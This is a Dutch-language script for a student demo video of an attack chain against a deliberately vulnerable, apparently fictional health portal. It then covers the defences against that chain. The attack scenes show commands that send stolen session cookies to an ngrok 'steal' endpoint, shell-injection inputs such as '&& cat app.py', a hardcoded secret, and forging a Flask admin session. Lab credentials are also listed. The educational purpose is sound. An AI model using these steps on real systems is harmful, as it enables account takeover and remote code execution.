# Opname-draaiboek — HealthBridge demo-video

Stap-voor-stap script voor de **video-opname** van de presentatie/demo (vereist als
downloadbare link bij de inlevering). Richtduur: **8–12 minuten**. Neem op met OBS Studio
of de ingebouwde schermopname; spreek rustig in en toon telkens wat je doet.

De app draait live op **https://healthbridge-lab-app.azurewebsites.net**. Lokaal testen kan
met `cd app && docker compose up -d` (poort 8080).

---

## Voorbereiding (vóór de opname)

- [ ] App bereikbaar (Azure-URL of http://localhost:8080)
- [ ] `pip install -r red-team/tools/requirements.txt`
- [ ] Twee browservensters: één normaal (aanvaller), één **incognito** (slachtoffer)
- [ ] Terminal open in `red-team/tools/`
- [ ] Voor de live capture: `ngrok` geïnstalleerd + ingelogd
- [ ] OWASP ZAP-rapport open (reflected XSS zichtbaar)
- [ ] GitHub Actions-run (rood) open; Sentinel Logs open (optioneel)
- [ ] Schermopname getest (beeld + geluid)

---

## Scène 1 — Intro & context (1 min)
- Toon de **publieke website** (home → over ons → team → contact).
- "HealthBridge is een fictief Belgisch zorgportaal in Azure. We tonen een volledige
  aanvalsketen én de verdediging ertegen. Ons scenario PHANTOM-MED is gebaseerd op de
  ALPHV/BlackCat-groep (Change Healthcare, 2024)."
- Log kort in als `dr.peeters` / `Peeters!456`, toon het dashboard, log uit.

## Scène 2 — De scan (1 min)
- Toon het **ZAP-rapport**: *Cross Site Scripting (Reflected)* op `/login`, plus
  *Cookie without HttpOnly flag*.
- "DAST vond een reflected XSS op de loginpagina en een cookie zonder HttpOnly. Dat wordt
  ons toegangspunt."

## Scène 3 — Session capture via XSS (2,5 min)
- Terminal 1: `ngrok http 9000` — kopieer de https-URL.
- Terminal 2:
  `python live_capture.py --catcher-port 9000 --catcher-url https://<jouw-ngrok>.ngrok-free.app/steal`
- Kopieer de geprinte `/login?msg=...`-link naar het **incognitovenster**.
- Log daar in als `dr.peeters` / `Peeters!456`.
- Terug naar de terminal: toon **COOKIE OPGEVANGEN** en **SESSIE OVERGENOMEN**.
- "Op het moment van inloggen stuurt de payload de session-cookie naar ons — de cookie
  heeft geen HttpOnly. We zijn dr.peeters, zonder zijn wachtwoord. Dit is MITRE T1539."
- *(Alternatief zonder ngrok: `python mitm_demo.py`.)*

## Scène 4 — Command injection → RCE → de app key catchen (2 min)
- Zet de buitgemaakte `session`-cookie in de browser (DevTools → Application → Cookies) →
  refresh → ga naar **/diagnostics**.
- Vul in het "Host"-veld achtereenvolgens in (de server draait `getent hosts <invoer>`
  in een shell):

| Invoer | Resultaat |
|--------|-----------|
| `&& ls` | lijst van alle bestanden (app.py, init_db.sql, local.db, templates, ...) |
| `&& cat app.py` | broncode — hierin: **`app.secret_key = 'healthbridge2024'`** |

- "De diagnosepagina plakt invoer rechtstreeks in een shell — remote code execution
  (CWE-78, CVSS 9.8). We lezen de broncode en vinden het **hardcoded session-secret**."

## Scène 5 — FINALE: session forgery met het secret (1,5 min)
- Terminal:
  `python session_demo.py --secret healthbridge2024 --user admin --url https://healthbridge-lab-app.azurewebsites.net`
```
=== Flask session forgery ===
[1] Secret : healthbridge2024
[2] Payload: {'user': 'admin'}
[3] Geforgede cookie:
    session=eyJ1c2VyIjoiYWRtaW4ifQ....
[4] SESSIE VERVALST — ingelogd als 'admin' zonder wachtwoord.
```
- Plak de geforgede `session`-cookie in de browser → refresh → je bent **admin**.
- "Flask-sessies zijn slechts HMAC-gesigneerde cookies. Met het gevonden secret forgen we
  zelf een geldige **admin**-sessie — zonder wachtwoord, zonder een sessie te stelen. Wie
  het secret kent, bezit élke sessie. OWASP A02 / CWE-798, MITRE T1078."

**➡️ Hier stopt de aanval.**

> **Niet in de demo, wél in het rapport:** dezelfde command injection kan ook de volledige
> users-tabel dumpen, en de wachtwoorden staan als **ongezouten MD5** (CWE-916) — offline
> kraakbaar. Zie het remediatie-rapport.

## Scène 6 — Verdediging: pipeline & detectie (2 min)
- GitHub Actions: toon de **rode** security-pipeline (Gitleaks, Semgrep, Trivy, ZAP, Checkov).
- "Elke kwetsbaarheid wordt vóór deployment gevonden; de security gate blokkeert."
- Sentinel: toon KQL-regel **09 (web-app injection)** en een alert.
- IR-playbook: wijs de containment-stappen aan (sessies invalideren, secret roteren, patchen).

## Scène 7 — Remediatie & afsluiting (1 min)
- Toon het **remediatierapport** (voor/na pipeline-tabel).
- "Fixes: geen shell + allowlist, output-escaping + CSP, HttpOnly-cookies, secret in Key
  Vault, bcrypt met salt, least-privilege RBAC. Daarna gaat de pipeline groen."
- Sluit af met de kernboodschap: **diepteverdediging** — meerdere kleine fouten samen
  veroorzaken de breach; shift-left + detectie + respons breken de keten.

---

## Taakverdeling in de video
| Spreker | Scènes |
|---------|--------|
| Ilkay | 1–2 (context, scan, architectuur/CTI) |
| Burak | 3–5 (live aanvallen) |
| Ferre | 6–7 (pipeline, detectie, remediatie) |

> Tip: knip lange installs/wachttijden eruit in de montage; houd het tempo hoog.

---

## Samenvatting van de keten (voor de slide)
`reflected XSS op /login` → `session token gestolen (MitM)` → `ingelogd zonder wachtwoord`
→ `command injection op /diagnostics (RCE)` → `hardcoded secret uit de broncode gelezen`
→ `admin-sessie geforged met het secret` → **volledige accountovername, zonder wachtwoord**.
